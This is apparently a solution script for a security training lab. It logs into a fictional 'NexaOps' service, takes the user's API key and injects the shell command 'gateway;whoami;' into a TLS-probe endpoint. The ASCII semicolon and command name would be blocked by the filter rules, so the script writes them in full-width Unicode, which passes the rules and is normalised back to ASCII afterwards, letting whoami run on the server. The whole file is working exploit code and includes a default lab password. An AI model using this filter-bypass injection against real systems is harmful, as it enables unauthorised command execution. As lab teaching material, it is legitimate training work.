#!/usr/bin/env python3
"""Lab 39 solution: a TLS probe behind normalising edge rules (Python 3 standard library only).

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen, copies the API key from My account, shows that the edge rules block ASCII separators and
command names, fingerprints the NFKC normalisation NexaOps applies after the rules, then sends a full-width
semicolon and full-width letters so that tls-api-01 runs whoami. Exits 0 when whoami's output comes back.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request


def sign_in(base, username, password):
    """Sign in through the NexaOps login page and return the user's API key (My account)."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(base + "/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
    form = {"username": username, "password": password, "csrf_token": next(g for g in token.groups() if g)}
    opener.open(base + "/login", urllib.parse.urlencode(form).encode(), timeout=30)
    account = opener.open(base + "/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        sys.exit(f"could not sign in as {username}")
    return key.group(1)


def call(base, key, method, path, body=None):
    data = json.dumps(body).encode() if body is not None else None
    request = urllib.request.Request(base + path, data=data, method=method,
                                     headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def full_width(text):
    """ASCII letters and ; written with their full-width forms (U+FF01 to U+FF5E)."""
    return "".join(chr(ord(c) + 0xFEE0) if "!" <= c <= "~" else c for c in text)


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps address (the NexaOps port)")
    args = parser.parse_args()
    base = args.url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    probe = "/api/v2/network/tls-probe"

    status, body = call(base, key, "POST", probe, {"host": "gateway;whoami;", "port": 8480})
    print(f"[1] ASCII payload: {status} {body.get('error', {}).get('details')}")
    if status != 403:
        sys.exit("expected the edge rule set to block an ASCII separator")

    status, body = call(base, key, "POST", probe, {"host": full_width("gateway"), "port": 8480})
    print(f"[2] full-width host {full_width('gateway')!r}: {status}, probed host {body.get('host')!r}")
    if status != 200 or body.get("host") != "gateway":
        sys.exit("the host is not normalised after the rules")

    payload = full_width("gateway;whoami;")
    status, body = call(base, key, "POST", probe, {"host": payload, "port": 8480})
    print(f"[3] payload {payload!r} ({len(payload)} characters): {status}")
    if status != 200:
        sys.exit(f"the probe refused the payload: {body.get('error', {}).get('message')}")
    for line in body.get("output", []):
        print("    " + line)
    user = next((line for line in body.get("output", []) if re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", line)), None)
    if not user:
        sys.exit("whoami did not run")
    print(f"whoami ran on {body.get('probe')} as {user}")


if __name__ == "__main__":
    main()
